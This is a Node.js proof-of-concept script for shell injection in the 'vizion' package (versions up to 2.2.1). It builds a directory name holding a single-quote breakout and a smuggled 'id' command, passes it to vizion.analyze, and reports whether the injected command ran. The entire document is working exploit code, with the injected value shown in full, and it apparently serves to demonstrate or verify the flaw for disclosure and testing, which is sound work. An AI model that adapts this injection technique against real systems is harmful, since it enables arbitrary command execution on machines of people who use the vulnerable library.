// vizion <= 2.2.1: shell injection through the `folder` argument (single quote breaks out of cd '<folder>')
const vizion = require("vizion"), fs = require("fs"), path = require("path"), os = require("os"), { execSync } = require("child_process");
const base = fs.mkdtempSync(path.join(os.tmpdir(), "vizion-poc-"));
const evil = path.join(base, "repo'; id > vizion-pwned.txt; echo '");   // a directory name; no "/" allowed, so output goes to cwd
fs.mkdirSync(evil); execSync("git init -q && git -c user.name=poc -c user.email=poc@example.invalid commit -q --allow-empty -m init", { cwd: evil });   // any normal repo with one commit
process.chdir(base);
vizion.analyze({ folder: evil }, () => {
  const out = path.join(base, "vizion-pwned.txt");
  console.log(fs.existsSync(out) ? "[+] vizion.analyze executed injected command: " + fs.readFileSync(out, "utf8").trim() : "[-] not executed");
  fs.rmSync(base, { recursive: true, force: true });
});
